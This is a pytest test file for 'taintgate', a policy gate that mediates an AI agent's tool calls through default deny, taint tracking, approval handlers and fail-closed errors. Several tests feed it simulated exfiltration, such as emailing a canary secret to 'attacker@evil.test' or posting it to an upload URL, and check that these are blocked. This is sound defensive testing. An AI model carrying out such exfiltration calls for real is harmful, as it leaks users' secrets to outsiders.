"""Unit tests for Gate mediation (FR-04)."""

from __future__ import annotations

import socket
from collections.abc import Mapping
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

import pytest

from taintgate.gate import REASON_APPROVAL_DENIED, REASON_TOOL_ERROR, Gate
from taintgate.models import (
    Approval,
    Decision,
    EvalResult,
    GateOutcome,
    Reason,
    ToolCall,
    Trust,
)
from taintgate.policy import (
    REASON_ALLOW_PERMITTED,
    REASON_APPROVAL_REQUIRED,
    REASON_DEFAULT_DENY,
    REASON_RECIPIENT_DOMAIN,
    REASON_TAINT_DENY,
    REASON_TAINT_REQUIRE_APPROVAL,
    Policy,
    load_bundled_policy,
    parse_policy,
)
from taintgate.taint import TaintRegistry
from taintgate.tools.base import ToolResult
from taintgate.tools.mock import MockWorld

SECRET = "CANARY-GATE-7F3A-91C2-DE44-TEST"


@dataclass
class SpyTool:
    """Records calls and returns a canned result (or raises)."""

    name: str
    result: ToolResult = field(default_factory=lambda: ToolResult(output="ok", trust=Trust.TRUSTED))
    calls: list[dict[str, Any]] = field(default_factory=list)
    error: Exception | None = None

    def run(self, args: Mapping[str, Any]) -> ToolResult:
        self.calls.append(dict(args))
        if self.error is not None:
            raise self.error
        return self.result


def _codes(outcome: GateOutcome) -> list[str]:
    return [reason.code for reason in outcome.reasons]


def _policy(tools: dict[str, Any]) -> Policy:
    return parse_policy({"version": 1, "tools": tools})


def _tainted_registry() -> TaintRegistry:
    registry = TaintRegistry()
    registry.register("read_inbox#inbox", "read_inbox", f"note: {SECRET}")
    return registry


def _sink_spies() -> dict[str, SpyTool]:
    return {
        "send_email": SpyTool("send_email"),
        "http_post": SpyTool("http_post"),
        "delete_file": SpyTool("delete_file"),
    }


# ---------------------------------------------------------------------------
# Unknown tools / default deny
# ---------------------------------------------------------------------------


def test_unknown_tool_is_denied_and_tool_not_called() -> None:
    spy = SpyTool("mystery")
    gate = Gate(load_bundled_policy(), TaintRegistry(), {"mystery": spy})
    outcome = gate.mediate("c1", "mystery", {"x": "y"})
    assert outcome == GateOutcome(
        executed=False,
        decision=Decision.DENY,
        result=None,
        reasons=outcome.reasons,
        approval=Approval(required=False, granted=False, approver=None),
    )
    assert _codes(outcome) == [REASON_DEFAULT_DENY]
    assert "mystery" in outcome.reasons[0].detail
    assert spy.calls == []


def test_policy_allows_tool_but_implementation_missing_fails_closed() -> None:
    policy = _policy({"echo": {"effect": "read", "output_trust": "trusted"}})
    gate = Gate(policy, TaintRegistry(), {})
    outcome = gate.mediate("c1", "echo", {"text": "hi"})
    assert outcome.executed is False
    assert outcome.decision is Decision.DENY
    assert outcome.result is None
    assert _codes(outcome) == [REASON_DEFAULT_DENY]
    assert "not available for execution" in outcome.reasons[0].detail


def test_handler_not_called_for_unknown_tool_even_when_approval_granted() -> None:
    def handler(call: ToolCall, result: EvalResult) -> bool:
        raise AssertionError("handler must not be called")

    gate = Gate(load_bundled_policy(), TaintRegistry(), _sink_spies())
    outcome = gate.mediate("c1", "unknown_tool", {}, handler)
    assert outcome.decision is Decision.DENY
    assert _codes(outcome) == [REASON_DEFAULT_DENY]


# ---------------------------------------------------------------------------
# Pure allow / deny: handler must never be consulted
# ---------------------------------------------------------------------------


def test_pure_allow_executes_without_consulting_handler() -> None:
    def handler(call: ToolCall, result: EvalResult) -> bool:
        raise AssertionError("handler must not be called for a pure allow")

    spy = SpyTool("read_inbox", ToolResult("hello", Trust.UNTRUSTED))
    gate = Gate(load_bundled_policy(), TaintRegistry(), {"read_inbox": spy})
    outcome = gate.mediate("c1", "read_inbox", {"mailbox": "inbox"}, handler)
    assert outcome.executed is True
    assert outcome.decision is Decision.ALLOW
    assert outcome.result == "hello"
    assert _codes(outcome) == [REASON_ALLOW_PERMITTED]
    assert outcome.approval == Approval(required=False, granted=False, approver=None)
    assert spy.calls == [{"mailbox": "inbox"}]


def test_deny_never_executes_or_consults_handler() -> None:
    def handler(call: ToolCall, result: EvalResult) -> bool:
        raise AssertionError("handler must not be called when a deny exists")

    spies = _sink_spies()
    gate = Gate(load_bundled_policy(), _tainted_registry(), spies)
    outcome = gate.mediate(
        "c1",
        "send_email",
        {"to": "attacker@evil.test", "subject": "files", "body": SECRET},
        handler,
    )
    assert outcome.executed is False
    assert outcome.decision is Decision.DENY
    assert outcome.result is None
    assert _codes(outcome) == [REASON_RECIPIENT_DOMAIN]
    assert spies["send_email"].calls == []
    assert outcome.approval == Approval(required=False, granted=False, approver=None)


def test_taint_deny_never_executes() -> None:
    spies = _sink_spies()
    gate = Gate(load_bundled_policy(), _tainted_registry(), spies)
    outcome = gate.mediate(
        "c1",
        "http_post",
        {"url": "https://api.acme.test/upload", "body": SECRET},
    )
    assert outcome.executed is False
    assert outcome.decision is Decision.DENY
    assert _codes(outcome) == [REASON_TAINT_DENY]
    assert spies["http_post"].calls == []


def test_approval_cannot_unlock_a_constraint_deny() -> None:
    calls: list[str] = []

    def handler(call: ToolCall, result: EvalResult) -> bool:
        calls.append("called")
        return True

    spies = _sink_spies()
    gate = Gate(load_bundled_policy(), _tainted_registry(), spies, approver="cli:auto")
    outcome = gate.mediate(
        "c1",
        "send_email",
        {"to": "attacker@evil.test", "subject": "files", "body": SECRET},
        handler,
    )
    assert outcome.executed is False
    assert outcome.decision is Decision.DENY
    assert _codes(outcome) == [REASON_RECIPIENT_DOMAIN]
    assert calls == []
    assert spies["send_email"].calls == []


# ---------------------------------------------------------------------------
# Approval handling
# ---------------------------------------------------------------------------


def _approval_call(spies: dict[str, SpyTool], registry: TaintRegistry, **kwargs: Any) -> Gate:
    return Gate(load_bundled_policy(), registry, spies, **kwargs)


def test_require_approval_without_handler_denies() -> None:
    spies = _sink_spies()
    gate = _approval_call(spies, _tainted_registry())
    outcome = gate.mediate(
        "c1", "send_email", {"to": "teammate@acme.test", "subject": "n", "body": SECRET}
    )
    assert outcome.executed is False
    assert outcome.decision is Decision.DENY
    assert outcome.result is None
    assert _codes(outcome) == [
        REASON_TAINT_REQUIRE_APPROVAL,
        REASON_APPROVAL_REQUIRED,
        REASON_APPROVAL_DENIED,
    ]
    assert outcome.approval == Approval(required=True, granted=False, approver=None)
    assert spies["send_email"].calls == []


def test_require_approval_handler_false_never_executes() -> None:
    seen: list[tuple[ToolCall, EvalResult]] = []

    def handler(call: ToolCall, result: EvalResult) -> bool:
        seen.append((call, result))
        return False

    spies = _sink_spies()
    gate = _approval_call(spies, _tainted_registry(), approver="cli:user")
    outcome = gate.mediate(
        "c9", "send_email", {"to": "teammate@acme.test", "subject": "n", "body": SECRET}, handler
    )
    assert outcome.executed is False
    assert outcome.decision is Decision.DENY
    assert _codes(outcome) == [
        REASON_TAINT_REQUIRE_APPROVAL,
        REASON_APPROVAL_REQUIRED,
        REASON_APPROVAL_DENIED,
    ]
    assert outcome.approval == Approval(required=True, granted=False, approver=None)
    assert spies["send_email"].calls == []
    assert len(seen) == 1
    call, eval_result = seen[0]
    assert call == ToolCall(
        call_id="c9",
        tool="send_email",
        args={"to": "teammate@acme.test", "subject": "n", "body": SECRET},
    )
    assert eval_result.decision is Decision.REQUIRE_APPROVAL
    assert [reason.code for reason in eval_result.reasons] == [
        REASON_TAINT_REQUIRE_APPROVAL,
        REASON_APPROVAL_REQUIRED,
    ]


def test_handler_returning_truthy_non_bool_is_not_an_approval() -> None:
    def handler(call: ToolCall, result: EvalResult) -> Any:
        return "yes"

    spies = _sink_spies()
    gate = _approval_call(spies, _tainted_registry())
    outcome = gate.mediate(
        "c1", "send_email", {"to": "teammate@acme.test", "subject": "n", "body": SECRET}, handler
    )
    assert outcome.decision is Decision.DENY
    assert outcome.approval.granted is False
    assert spies["send_email"].calls == []


def test_handler_exception_fails_closed() -> None:
    def handler(call: ToolCall, result: EvalResult) -> bool:
        raise RuntimeError("approval channel down")

    spies = _sink_spies()
    gate = _approval_call(spies, _tainted_registry())
    outcome = gate.mediate(
        "c1", "send_email", {"to": "teammate@acme.test", "subject": "n", "body": SECRET}, handler
    )
    assert outcome.executed is False
    assert outcome.decision is Decision.DENY
    assert _codes(outcome)[-1] == REASON_APPROVAL_DENIED
    assert outcome.approval == Approval(required=True, granted=False, approver=None)
    assert spies["send_email"].calls == []


def test_require_approval_handler_true_reevaluates_and_executes() -> None:
    spies = _sink_spies()
    gate = _approval_call(spies, _tainted_registry(), approver="cli:auto")
    outcome = gate.mediate(
        "c1",
        "send_email",
        {"to": "teammate@acme.test", "subject": "n", "body": SECRET},
        lambda call, result: True,
    )
    assert outcome.executed is True
    assert outcome.decision is Decision.ALLOW
    assert outcome.result == "ok"
    assert _codes(outcome) == [
        REASON_TAINT_REQUIRE_APPROVAL,
        REASON_APPROVAL_REQUIRED,
        REASON_ALLOW_PERMITTED,
    ]
    assert outcome.approval == Approval(required=True, granted=True, approver="cli:auto")
    assert spies["send_email"].calls == [
        {"to": "teammate@acme.test", "subject": "n", "body": SECRET}
    ]


def test_approver_defaults_to_scripted_and_cli_user_is_configurable() -> None:
    policy = _policy(
        {
            "delete_file": {
                "effect": "destructive",
                "output_trust": "trusted",
                "approval": "always",
            }
        }
    )
    for label, expected in ((None, "scripted:approved"), ("cli:user", "cli:user")):
        spy = SpyTool("delete_file")
        kwargs = {} if label is None else {"approver": label}
        gate = Gate(policy, TaintRegistry(), {"delete_file": spy}, **kwargs)
        outcome = gate.mediate("c1", "delete_file", {"path": "a.txt"}, lambda c, r: True)
        assert outcome.executed is True
        assert outcome.decision is Decision.ALLOW
        assert _codes(outcome) == [REASON_APPROVAL_REQUIRED, REASON_ALLOW_PERMITTED]
        assert outcome.approval == Approval(required=True, granted=True, approver=expected)


# ---------------------------------------------------------------------------
# Taint registration after execution
# ---------------------------------------------------------------------------


def test_untrusted_output_is_registered_with_expected_source_id() -> None:
    output = f"inbox body with {SECRET} inside"
    spy = SpyTool("read_inbox", ToolResult(output, Trust.UNTRUSTED))
    registry = TaintRegistry()
    gate = Gate(load_bundled_policy(), registry, {"read_inbox": spy, **_sink_spies()})
    outcome = gate.mediate("m1", "read_inbox", {"mailbox": "inbox"})
    assert outcome.executed is True
    assert outcome.result == output
    assert [(source.source_id, source.tool, source.text) for source in registry.sources] == [
        ("read_inbox#m1", "read_inbox", output)
    ]
    # The registered output now taints a later call in the same session.
    later = gate.mediate("m2", "http_post", {"url": "https://api.acme.test/upload", "body": output})
    assert later.decision is Decision.DENY
    assert _codes(later) == [REASON_TAINT_DENY]


def test_policy_trusted_output_is_not_registered() -> None:
    policy = _policy({"read_note": {"effect": "read", "output_trust": "trusted"}})
    spy = SpyTool("read_note", ToolResult(SECRET, Trust.UNTRUSTED))
    registry = TaintRegistry()
    gate = Gate(policy, registry, {"read_note": spy})
    outcome = gate.mediate("c1", "read_note", {})
    assert outcome.executed is True
    assert registry.sources == ()


def test_untrusted_output_with_trusted_result_is_not_registered() -> None:
    spy = SpyTool("read_inbox", ToolResult(SECRET, Trust.TRUSTED))
    registry = TaintRegistry()
    gate = Gate(load_bundled_policy(), registry, {"read_inbox": spy})
    outcome = gate.mediate("c1", "read_inbox", {})
    assert outcome.executed is True
    assert registry.sources == ()


def test_empty_output_is_not_registered() -> None:
    spy = SpyTool("read_inbox", ToolResult("", Trust.UNTRUSTED))
    registry = TaintRegistry()
    gate = Gate(load_bundled_policy(), registry, {"read_inbox": spy})
    outcome = gate.mediate("c1", "read_inbox", {})
    assert outcome.executed is True
    assert outcome.result == ""
    assert registry.sources == ()


def test_failed_read_from_mock_world_is_not_registered(sandbox_dir: Path) -> None:
    world = MockWorld({"files": {"present.txt": "hello"}}, sandbox_dir)
    registry = TaintRegistry()
    gate = Gate(load_bundled_policy(), registry, world.tools)
    outcome = gate.mediate("c1", "read_file", {"path": "missing.txt"})
    assert outcome.executed is True
    assert outcome.decision is Decision.ALLOW
    assert outcome.result is not None and outcome.result.startswith("error:")
    assert registry.sources == ()


def test_registration_uses_call_id_in_source_id_for_generated_ids() -> None:
    spy = SpyTool("read_file", ToolResult("content long enough to matter", Trust.UNTRUSTED))
    registry = TaintRegistry()
    gate = Gate(load_bundled_policy(), registry, {"read_file": spy})
    gate.mediate("step-4", "read_file", {"path": "a.txt"})
    assert [source.source_id for source in registry.sources] == ["read_file#step-4"]


# ---------------------------------------------------------------------------
# Tool crashes / caller data
# ---------------------------------------------------------------------------


def test_tool_exception_returns_fail_closed_tool_error() -> None:
    spy = SpyTool("read_inbox", error=ValueError("disk exploded"))
    gate = Gate(load_bundled_policy(), TaintRegistry(), {"read_inbox": spy})
    outcome = gate.mediate("c1", "read_inbox", {})
    assert outcome.executed is False
    assert outcome.decision is Decision.DENY
    assert outcome.result is None
    assert _codes(outcome) == [REASON_TOOL_ERROR]
    assert "ValueError" in outcome.reasons[0].detail
    assert "disk exploded" in outcome.reasons[0].detail


def test_tool_exception_detail_is_clipped_and_escaped() -> None:
    spy = SpyTool("read_inbox", error=RuntimeError("x" * 200))
    gate = Gate(load_bundled_policy(), TaintRegistry(), {"read_inbox": spy})
    outcome = gate.mediate("c1", "read_inbox", {})
    detail = outcome.reasons[0].detail
    assert len(detail) < 140
    assert detail.endswith("…")


def test_tool_exception_after_approval_still_denies() -> None:
    policy = _policy(
        {
            "wipe": {
                "effect": "destructive",
                "output_trust": "trusted",
                "approval": "always",
            }
        }
    )
    spy = SpyTool("wipe", error=OSError("nope"))
    gate = Gate(policy, TaintRegistry(), {"wipe": spy})
    outcome = gate.mediate("c1", "wipe", {}, lambda call, result: True)
    assert outcome.executed is False
    assert outcome.decision is Decision.DENY
    assert _codes(outcome) == [REASON_TOOL_ERROR]
    assert outcome.approval == Approval(required=True, granted=True, approver="scripted:approved")
    assert len(spy.calls) == 1


def test_mediate_does_not_mutate_caller_args() -> None:
    spy = SpyTool("read_inbox", ToolResult("hi", Trust.TRUSTED))
    gate = Gate(load_bundled_policy(), TaintRegistry(), {"read_inbox": spy})
    args: dict[str, Any] = {"mailbox": "inbox", "nested": {"k": [1, 2]}}
    outcome = gate.mediate("c1", "read_inbox", args)
    assert outcome.executed is True
    assert args == {"mailbox": "inbox", "nested": {"k": [1, 2]}}
    assert spy.calls == [args]
    assert spy.calls[0] is not args


def test_no_network_fixture_blocks_sockets() -> None:
    with pytest.raises(AssertionError, match="network access is disabled"):
        socket.socket()
    with pytest.raises(AssertionError, match="network access is disabled"):
        socket.create_connection(("example.com", 80))


def test_reasons_are_frozen_and_stable() -> None:
    reason = Reason(code=REASON_DEFAULT_DENY, detail="x")
    assert reason.code == "default.tool_not_allowed"
    assert reason.detail == "x"
